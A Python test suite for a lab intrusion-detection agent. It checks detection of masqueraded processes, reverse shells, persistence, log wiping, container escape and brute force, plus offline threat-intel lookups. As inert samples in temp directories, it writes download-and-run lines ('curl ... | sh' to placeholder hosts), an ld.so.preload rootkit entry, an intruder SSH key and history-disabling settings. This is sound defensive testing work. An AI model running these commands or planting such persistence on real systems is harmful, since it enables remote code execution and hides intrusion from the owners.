"""The 2026-12 detections (MITRE ATT&CK tagged) and threat intel, against REAL processes and files where possible:

1. agent: a process disguised as a kernel thread (it renames itself), a download-and-run one-liner on a command line,
   a reverse shell (a shell whose stdin is a TCP connection to another address), the executable hashes, and
   persistence on a scratch filesystem (ld.so.preload, a startup file, a new SSH key, a new cron job, history to
   /dev/null) with the baseline rule (the first scan reports changes to nothing);
2. detector: C2 addresses from the blocklists, file reputation raising and lowering, ATT&CK ids on every finding,
   the location kept last so the bridge's stop-it rules still apply;
3. intel: feed parsing (Feodo Tracker JSON, Spamhaus DROP NDJSON), CIDR matching, hash lookups (Team Cymru over DNS,
   CIRCL, VirusTotal, MalwareBazaar) through injected transports: nothing here touches the internet.
"""
import io, json, os, socket, subprocess, sys, tempfile, time, unittest, urllib.error
from pathlib import Path

HERE = Path(__file__).resolve().parent
XDR, ROOT = HERE.parent, HERE.parent.parent.parent
for p in (XDR, XDR / "agent", ROOT / "bridge"):
    sys.path.insert(0, str(p))
import labagent, labbridge  # noqa: E402
from labxdr.intel import Intel  # noqa: E402
from labxdr.runtime import Detector, KINDS, TECHNIQUE  # noqa: E402

LINUX = sys.platform.startswith("linux") and os.path.exists("/proc/self/stat")


def lan_ip():
    """A non-loopback address of this machine (no packet is sent), or None."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("192.0.2.1", 9))
        ip = s.getsockname()[0]
        return None if ip.startswith("127.") else ip
    except OSError:
        return None
    finally:
        s.close()


@unittest.skipUnless(LINUX, "reads /proc")
class AgentProcesses(unittest.TestCase):
    def setUp(self):
        self.kids = []
        self.rt = labagent.Runtime({"runtime_tools": False, "persist_every_s": 1e9})

    def tearDown(self):
        for p in self.kids:
            try:
                p.kill(); p.wait(timeout=5)
            except Exception:
                pass
            for f in (p.stdout, p.stdin):
                if f:
                    f.close()

    def spawn(self, argv, **kw):
        p = subprocess.Popen(argv, stdout=kw.pop("stdout", subprocess.PIPE), stderr=subprocess.DEVNULL, **kw)
        self.kids.append(p)
        return p

    def suspects(self):
        self.rt.sample(); time.sleep(0.3)
        return self.rt.sample()["suspects"]

    def test_disguised_process_and_one_liner(self):
        k = self.spawn([sys.executable, "-c", "open('/proc/self/comm','w').write('kworker/7:9')\nprint('ready',flush=True)\nimport time; time.sleep(30)"])
        self.assertEqual(k.stdout.readline().strip(), b"ready")
        o = self.spawn(["sh", "-c", "sleep 30 # curl -s http://example.invalid/x | sh"])
        time.sleep(0.3)
        got = {(s["kind"], s["pid"]): s for s in self.suspects()}
        self.assertIn(("masq.kthread", k.pid), got, list(got))
        self.assertRegex(got[("masq.kthread", k.pid)].get("sha256", ""), r"^[0-9a-f]{64}$", "the binary is hashed for a reputation lookup")
        self.assertIn(("exec.oneliner", o.pid), got, list(got))
        self.assertIn("curl -s http://example.invalid/x | sh", got[("exec.oneliner", o.pid)]["evidence"])
        self.assertNotIn(("masq.kthread", os.getpid()), got, "an ordinary process is not one")

    def test_reverse_shell(self):
        ip = lan_ip()
        if not ip:
            self.skipTest("no non-loopback address")
        srv = socket.socket(); srv.bind((ip, 0)); srv.listen(1); self.addCleanup(srv.close)
        cli = socket.create_connection(srv.getsockname()); self.addCleanup(cli.close)
        conn, _ = srv.accept(); self.addCleanup(conn.close)
        sh = self.spawn(["sh", "-c", "sleep 30"], stdin=cli.fileno(), stdout=cli.fileno())
        time.sleep(0.3)
        got = {(s["kind"], s["pid"]): s for s in self.suspects()}
        self.assertIn(("shell.socket", sh.pid), got, list(got))
        self.assertIn(f"TCP connection to {ip}:", got[("shell.socket", sh.pid)]["evidence"])
        plain = self.spawn(["sh", "-c", "sleep 30"], stdin=subprocess.DEVNULL)
        time.sleep(0.3)
        self.assertNotIn(("shell.socket", plain.pid), {(s["kind"], s["pid"]) for s in self.suspects()}, "a shell on a pipe is fine")

    def test_hexip_reads_proc_net_addresses(self):
        self.assertEqual(str(labagent._hexip("0100007F")), "127.0.0.1")
        self.assertEqual(str(labagent._hexip("1401A8C0")), "192.168.1.20")
        self.assertEqual(str(labagent._hexip("0000000000000000FFFF00001401A8C0")), "192.168.1.20", "IPv4-mapped IPv6")
        self.assertTrue(labagent._hexip("00000000000000000000000001000000").is_loopback)
        self.assertIsNone(labagent._hexip("zz"))


class Persistence(unittest.TestCase):
    def setUp(self):
        self.t = Path(tempfile.mkdtemp())
        self.fs, self.home = self.t / "fs", self.t / "home" / "alice"
        for d in ("etc/cron.d", "etc/systemd/system", "etc/profile.d"):
            (self.fs / d).mkdir(parents=True)
        (self.home / ".ssh").mkdir(parents=True)
        (self.home / ".config/systemd/user").mkdir(parents=True)
        (self.fs / "etc/crontab").write_text("17 * * * * root cd / && run-parts --report /etc/cron.hourly\n")
        (self.home / ".ssh/authorized_keys").write_text("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOld alice@laptop\n")
        (self.home / ".bashrc").write_text("alias ll='ls -l'\n")
        self.state = self.t / "state"; self.state.mkdir()
        self.rt = labagent.Runtime({"fs_root": str(self.fs), "audit_homes": [str(self.home)], "state_dir": str(self.state), "persist_every_s": 0})
        self.clock = 1000.0

    def tearDown(self):
        import shutil
        shutil.rmtree(self.t, True)

    def scan(self):
        self.clock += 10
        return {s["kind"]: s for s in self.rt._persistence(self.clock)}

    def test_baseline_then_changes_and_present_state(self):
        self.assertEqual(self.scan(), {}, "the first scan is the baseline: nothing to report on a clean host")
        (self.fs / "etc/ld.so.preload").write_text("/usr/lib/libprocesshider.so\n")
        with open(self.home / ".ssh/authorized_keys", "a") as fh:
            fh.write("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINew intruder\n")
        (self.fs / "etc/cron.d/update").write_text("*/5 * * * * root curl -fsSL http://203.0.113.9/x.sh | sh\n")
        (self.home / ".config/systemd/user/lab-backup-claude.timer").write_text("[Timer]\nOnCalendar=daily\n")
        (self.fs / "etc/systemd/system/backdoor.service").write_text("[Service]\nExecStart=/usr/local/bin/sync\n")
        with open(self.home / ".bashrc", "a") as fh:
            fh.write("export HISTFILE=/dev/null\n")
        os.symlink("/dev/null", self.home / ".bash_history")
        got = self.scan()
        self.assertEqual(sorted(got), ["evasion.history", "persist.cron", "persist.preload", "persist.rc", "persist.sshkey", "persist.systemd"])
        self.assertIn("libprocesshider", got["persist.preload"]["evidence"])
        self.assertIn("1 SSH key(s) added to ~alice/.ssh/authorized_keys", got["persist.sshkey"]["evidence"])
        self.assertEqual(got["persist.cron"]["severity"], "HIGH", "a cron job that downloads and runs code")
        self.assertIn("new cron job /etc/cron.d/update", got["persist.cron"]["evidence"])
        self.assertEqual(got["persist.systemd"]["severity"], "LOW")
        self.assertIn("backdoor.service", got["persist.systemd"]["evidence"], "the lab's own lab-* units are not reported")
        self.assertIn("HISTFILE=/dev/null", got["persist.rc"]["evidence"])
        again = self.scan()
        self.assertIn("persist.sshkey", again, "a change is held (24 h), not reported once and forgotten")
        rt2 = labagent.Runtime({"fs_root": str(self.fs), "audit_homes": [str(self.home)], "state_dir": str(self.state), "persist_every_s": 0})
        self.assertIn("persist.sshkey", {s["kind"] for s in rt2._persistence(self.clock + 20)}, "an agent restart keeps the baseline and what it holds")
        self.clock += 25 * 3600
        self.assertNotIn("persist.sshkey", self.scan(), "and lets it go after the hold")


class Behaviours(unittest.TestCase):
    """Part B.1.3: discovery bursts (live processes), and the stateful look: log wipe (a rotation is fine), auditd
    stopped, a container gaining host access, SSH brute force. Each with its benign look-alike."""
    def setUp(self):
        self.t = Path(tempfile.mkdtemp())
        self.fs = self.t / "fs"
        (self.fs / "var/log").mkdir(parents=True)
        (self.fs / "etc/audit").mkdir(parents=True)
        (self.fs / "etc/audit/auditd.conf").write_text("log_file = /var/log/audit/audit.log\n")
        (self.fs / "var/log/auth.log").write_bytes(b"x" * (200 << 10))
        (self.fs / "var/log/syslog").write_bytes(b"y" * (200 << 10))
        self.state = self.t / "state"; self.state.mkdir()
        self.rt = labagent.Runtime({"fs_root": str(self.fs), "state_dir": str(self.state), "persist_every_s": 0, "audit_homes": [str(self.t)]})
        self.answers = {"auditd": "active\n", "ps": "aaa\nbbb\n", "inspect": {"aaa": "/web|false|/srv/www,", "bbb": "/db|false|"}, "journal": ""}
        self.rt._tool = self.tool
        self.clock = 5000.0
        import shutil as sh
        self._which = sh.which
        labagent.shutil.which = lambda c: "/usr/bin/" + c
        self.addCleanup(setattr, labagent.shutil, "which", self._which)

    def tool(self, cmd, timeout=10, any_rc=False):
        if cmd[:2] == ["systemctl", "is-active"]:
            a = self.answers["auditd"]                   # systemd exits 3 for "inactive": only any_rc sees the answer
            return a if a.strip() == "active" or any_rc else None
        if cmd[:2] == ["docker", "ps"]:
            return self.answers["ps"]
        if cmd[:2] == ["docker", "inspect"]:
            return self.answers["inspect"].get(cmd[-1])
        if cmd[0] == "journalctl":
            return self.answers["journal"]
        return None

    def look(self):
        self.clock += 400
        return {s["kind"]: s for s in self.rt._behaviours(self.clock)}

    def test_baseline_then_each_sign_and_its_look_alike(self):
        self.assertEqual(self.look(), {}, "the first look only records")
        (self.fs / "var/log/syslog.1").write_bytes(b"old")                  # a rotation: logrotate copies, then truncates
        os.utime(self.fs / "var/log/syslog.1", (self.clock + 400, self.clock + 400))
        with open(self.fs / "var/log/syslog", "r+b") as fh:
            fh.truncate(10)
        self.answers["journal"] = "".join(f"Failed password for root from 203.0.113.7 port {i} ssh2\n" for i in range(25)) + \
            "Failed password for alice from 192.168.1.50 port 1 ssh2\n" * 3
        got = self.look()
        self.assertEqual(sorted(got), ["access.bruteforce"], "a rotated log is not a wipe")
        self.assertIn("25 failed SSH logins from one address", got["access.bruteforce"]["evidence"])
        self.assertNotIn("203.0.113.7", got["access.bruteforce"]["evidence"], "no address in the evidence")
        with open(self.fs / "var/log/auth.log", "r+b") as fh:          # wiped in place, no rotation
            fh.truncate(100)
        self.answers.update(auditd="inactive\n", journal="", ps="aaa\nbbb\nccc\n",
                            inspect={"aaa": "/web|false|/srv/www,", "bbb": "/db|false|", "ccc": "/helper|true|/var/run/docker.sock,"})
        got = self.look()
        self.assertEqual(sorted(got), ["access.bruteforce", "escape.container", "evasion.auditd", "evasion.logwipe"], "held, and the new ones")
        self.assertEqual(got["evasion.logwipe"]["severity"], "HIGH")
        self.assertIn("/var/log/auth.log shrank from 200 KiB", got["evasion.logwipe"]["evidence"])
        self.assertIn("container helper appeared with docker.sock and privileged", got["escape.container"]["evidence"])
        rt2 = labagent.Runtime({"fs_root": str(self.fs), "state_dir": str(self.state), "persist_every_s": 0, "audit_homes": [str(self.t)]})
        rt2._tool = self.tool
        self.assertIn("escape.container", {s["kind"] for s in rt2._behaviours(self.clock + 400)}, "a restart keeps what it holds")
        self.clock += 25 * 3600
        self.assertEqual(self.look(), {}, "let go after the hold; the baseline moved on")

    def test_docker_failure_keeps_the_baseline(self):
        self.answers.update(ps="aaa\n", inspect={"aaa": "/cadvisor|true|/var/run/docker.sock,"})
        self.assertEqual(self.look(), {}, "the first look records cadvisor as it is")
        self.answers.update(ps=None)                                         # docker timed out at this look
        self.assertEqual(self.look(), {})
        self.answers.update(ps="aaa\n")
        self.assertEqual(self.look(), {}, "a failed call is not an empty baseline: cadvisor is not 'new'")

    def test_discovery_burst_from_live_processes(self):
        code = "import sys,time; open('/proc/self/comm','w').write(sys.argv[1]); print('ok',flush=True); time.sleep(30)"
        kids = []
        try:
            parent = subprocess.Popen(["sh", "-c", " & ".join(f"{sys.executable} -c \"{code}\" {n}" for n in ("whoami", "uname", "hostname", "getent")) + " & wait"],
                                      stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, start_new_session=True)
            kids.append(parent)
            for _ in range(4):
                parent.stdout.readline()
            lone = subprocess.Popen([sys.executable, "-c", code, "find"], stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
            kids.append(lone); lone.stdout.readline()
            rt = labagent.Runtime({"runtime_tools": False, "persist_every_s": 1e9})
            rt.sample(); time.sleep(0.2)
            got = [s for s in rt.sample()["suspects"] if s["kind"] == "discovery.burst"]
            self.assertEqual([s["pid"] for s in got], [parent.pid], got)
            self.assertIn("4 discovery commands at once", got[0]["evidence"])
        finally:
            import signal
            for k in kids:
                try:
                    os.killpg(k.pid, signal.SIGKILL) if k is kids[0] else k.kill()       # the shell and its children
                except OSError:
                    pass
                k.wait(timeout=5); k.stdout.close()


class FakeIntel:
    def __init__(self, ips=None, hashes=None):
        self.ips, self.hashes = ips or {}, hashes or {}

    def ip_listed(self, ip):
        return self.ips.get(ip)

    def hash_verdict(self, sha256, md5=None):
        return self.hashes.get(sha256)


class Detection(unittest.TestCase):
    def det(self, intel=None):
        return Detector({"poll_seconds": 60}, intel)

    def test_every_kind_has_a_technique_and_findings_carry_it(self):
        self.assertEqual([k for k in KINDS if k not in TECHNIQUE and k != "oom"], [])
        d = self.det()
        rt = {"ncpu": 4, "suspects": [{"kind": "shell.socket", "service": "web", "svc_kind": "docker", "comm": "sh", "pid": 7,
                                       "evidence": "has its input/output on a TCP connection to 203.0.113.5:4444", "cpu": None}]}
        c = d.candidates(rt)["shell.socket|web"]
        self.assertTrue(c["text"].startswith("possible reverse shell: sh (pid 7)") and c["text"].endswith(" in container web"), c["text"])
        self.assertTrue(c["fix"].startswith("[ATT&CK T1059.004]"))
        acts = [a for a in self._actions(c) if a["verb"] == "container.stop"]
        self.assertEqual(acts[0]["args"], {"container": "web"}, "the bridge proposes stopping that container")

    def _actions(self, c):
        doc = {"schema": "lab.audit/1", "tool": "t", "collected_at": "2026-12-01T00:00:00Z", "host": "h",
               "findings": [{"id": "a" * 12, "severity": c["severity"], "area": "runtime", "text": c["text"], "fix": c["fix"]}]}
        with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False) as fh:
            json.dump(doc, fh)
        out = subprocess.run([sys.executable, "-I", str(ROOT / "bridge/labbridge.py"), "actions", fh.name], capture_output=True, text=True)
        os.unlink(fh.name)
        return [json.loads(l) for l in out.stdout.splitlines() if l.strip()]

    def test_new_behaviours_become_findings_with_techniques(self):
        d = self.det()
        rt = {"ncpu": 4, "suspects": [
            {"kind": "discovery.burst", "service": "web", "svc_kind": "docker", "comm": "", "pid": 9, "evidence": "4 discovery commands at once under one parent (id, uname, w, whoami)", "cpu": None},
            {"kind": "lateral.ssh", "service": "backup.service", "svc_kind": "systemd", "comm": "ssh", "pid": 10, "evidence": "opened an SSH session to another LAN host (192.168.1.30)", "cpu": None},
            {"kind": "evasion.logwipe", "service": "host", "svc_kind": "host", "comm": "", "pid": None, "evidence": "/var/log/auth.log shrank from 200 KiB to 0 KiB without a rotation", "cpu": None, "severity": "HIGH"},
            {"kind": "evasion.auditd", "service": "host", "svc_kind": "host", "comm": "", "pid": None, "evidence": "auditd was running and is now inactive", "cpu": None},
            {"kind": "escape.container", "service": "host", "svc_kind": "host", "comm": "", "pid": None, "evidence": "container helper appeared with docker.sock", "cpu": None},
            {"kind": "access.bruteforce", "service": "host", "svc_kind": "host", "comm": "", "pid": None, "evidence": "25 failed SSH logins from one address in 6 min", "cpu": None}]}
        c = d.candidates(rt)
        by = {v["kind"]: v for v in c.values()}
        self.assertEqual(sorted(by), ["access.bruteforce", "discovery.burst", "escape.container", "evasion.auditd", "evasion.logwipe", "lateral.ssh"])
        self.assertTrue(by["discovery.burst"]["text"].endswith(" in container web"))
        self.assertTrue(by["lateral.ssh"]["fix"].startswith("[ATT&CK T1021.004]"))
        self.assertEqual(by["evasion.logwipe"]["severity"], "HIGH")
        fs = Detector.findings("h", {k: v for k, v in c.items()})
        self.assertEqual(sorted(t for f in fs for t in f["technique"]), ["T1021.004", "T1070.002", "T1082", "T1110", "T1562.001", "T1611"])

    def test_c2_and_reputation(self):
        bad, good = "a" * 64, "b" * 64
        intel = FakeIntel({"198.51.100.7": ("Feodo Tracker", "QakBot C2")},
                          {bad: {"verdict": "malicious", "detail": "VirusTotal: 51/72 engines"}, good: {"verdict": "known_good", "detail": "CIRCL hashlookup: known file sleep"}})
        d = self.det(intel)
        rt = {"ncpu": 4, "peers": [["198.51.100.7", 443], ["192.0.2.10", 443]],
              "suspects": [{"kind": "exec.tmp", "service": "app", "svc_kind": "docker", "comm": "x", "pid": 1, "evidence": "runs from /tmp/x", "sha256": bad, "cpu": None},
                           {"kind": "exec.tmp", "service": "ok", "svc_kind": "systemd", "comm": "sleep", "pid": 2, "evidence": "runs from /tmp/sleep", "sha256": good, "cpu": None}]}
        c = d.candidates(rt)
        self.assertEqual([k for k in c if k.startswith("net.c2")], ["net.c2|198.51.100.7"])
        self.assertIn("listed by Feodo Tracker (QakBot C2)", c["net.c2|198.51.100.7"]["text"])
        self.assertEqual(c["exec.tmp|app"]["severity"], "HIGH")
        self.assertTrue(c["exec.tmp|app"]["text"].endswith("; known malware (VirusTotal: 51/72 engines) in container app"), "the location stays last")
        self.assertEqual(c["exec.tmp|ok"]["severity"], "MED", "a file the world knows is probably legitimate: one level lower")
        hs = {}
        d.update(hs, {"ncpu": 4, "suspects": [dict(rt["suspects"][0], sha256="c" * 64)]})
        self.assertEqual(hs["rt"]["active"]["exec.tmp|app"]["text"].count("known malware"), 0)
        d.update(hs, {"ncpu": 4, "suspects": [rt["suspects"][0]]})
        self.assertIn("known malware", hs["rt"]["active"]["exec.tmp|app"]["text"], "a verdict that arrives later updates the active finding")


class Resp(io.BytesIO):
    def __enter__(self):
        return self

    def __exit__(self, *a):
        self.close()


class ThreatIntel(unittest.TestCase):
    def setUp(self):
        self.t = tempfile.mkdtemp()
        self.calls = []

    def intel(self, routes, dns=None, env=None):
        def opener(req, timeout):
            self.calls.append((req.full_url, dict(req.header_items())))
            for prefix, (code, body) in routes.items():
                if req.full_url.startswith(prefix):
                    if code != 200:
                        raise urllib.error.HTTPError(req.full_url, code, "x", {}, io.BytesIO(b""))
                    return Resp(body if isinstance(body, bytes) else json.dumps(body).encode())
            raise urllib.error.URLError("no route")

        def resolver(name):
            if (dns or {}).get(name):
                return dns[name]
            raise socket.gaierror("NXDOMAIN")
        for k, v in (env or {}).items():
            os.environ[k] = v
            self.addCleanup(os.environ.pop, k, None)
        cfg = {"intel": {"enabled": True, "vt_key_env": "T_VT", "abusech_key_env": "T_MB", "cymru": True, "circl": True, "vt_min_engines": 3,
                         "feeds": {"feodo": "https://feodo.test/ip.json", "spamhaus_drop_v4": "https://drop.test/v4.json"}}}
        return Intel(cfg, self.t, opener=opener, resolver=resolver, clock=lambda: 5000.0)

    def test_feeds_and_matching(self):
        i = self.intel({"https://feodo.test/": (200, [{"ip_address": "198.51.100.7", "port": 443, "malware": "QakBot", "status": "online"}]),
                        "https://drop.test/": (200, b'{"cidr":"203.0.113.0/24","sblid":"SBL1"}\n{"type":"metadata"}\n')})
        self.assertEqual(i.refresh_feeds(), 2)
        self.assertEqual(i.ip_listed("198.51.100.7"), ("Feodo Tracker", "QakBot C2"))
        self.assertEqual(i.ip_listed("203.0.113.99")[0], "Spamhaus DROP")
        self.assertIsNone(i.ip_listed("192.0.2.1"))
        self.assertIsNone(i.ip_listed("not an ip"))
        j = self.intel({})
        self.assertEqual(j.ip_listed("198.51.100.7")[0], "Feodo Tracker", "the lists survive a restart (data_dir/intel.json)")
        self.assertEqual(j.refresh_feeds(), 0)
        self.assertIsNotNone(j.ip_listed("198.51.100.7"), "a failed download keeps the lists it had")
        self.assertIn("feodo", j.status()["feed_errors"])

    def test_hash_lookups(self):
        sha, md5 = "d" * 64, "e" * 32
        i = self.intel({"https://hashlookup.circl.lu/": (404, None)}, dns={f"{md5}.malware.hash.cymru.com": "127.0.0.2"})
        self.assertIsNone(i.hash_verdict(sha, md5), "the first ask queues a lookup and never blocks")
        v = i.lookup(*i.q.get_nowait())
        self.assertEqual((v["verdict"], v["detail"]), ("malicious", "Team Cymru MHR: known malware"))
        self.assertEqual(i.hash_verdict(sha, md5)["verdict"], "malicious", "then it is cached")
        g = self.intel({"https://hashlookup.circl.lu/lookup/sha256/": (200, {"FileName": "./usr/bin/sleep", "source": "NSRL"})})
        self.assertEqual(g.lookup("f" * 64, "0" * 32)["verdict"], "known_good")
        vt = self.intel({"https://www.virustotal.com/api/v3/files/": (200, {"data": {"attributes": {"last_analysis_stats": {"malicious": 51, "suspicious": 1, "undetected": 20}}}}),
                         "https://mb-api.abuse.ch/": (200, {"query_status": "ok", "data": [{"signature": "Mirai"}]})},
                        env={"T_VT": "vt-key", "T_MB": "mb-key"})
        self.calls.clear()
        v = vt.lookup("1" * 64, "2" * 32)
        self.assertEqual(v["detail"], "MalwareBazaar: Mirai; VirusTotal: 51/72 engines")
        sent = {u.split("/")[2]: h for u, h in self.calls}
        self.assertEqual(sent["www.virustotal.com"].get("X-apikey"), "vt-key")
        self.assertEqual(sent["mb-api.abuse.ch"].get("Auth-key"), "mb-key")
        self.assertNotIn("hashlookup.circl.lu", sent, "once a source names it malware the rest are not asked")
        n = len(self.calls)
        vt.lookup("3" * 64)
        self.assertFalse(any("virustotal" in u for u, _ in self.calls[n:]), "VirusTotal's free tier: at most one lookup every 16 s")
        off = Intel({"intel": {"enabled": False}}, self.t)
        self.assertIsNone(off.hash_verdict(sha)); self.assertIsNone(off.ip_listed("198.51.100.7"))


if __name__ == "__main__":
    unittest.main(verbosity=1)
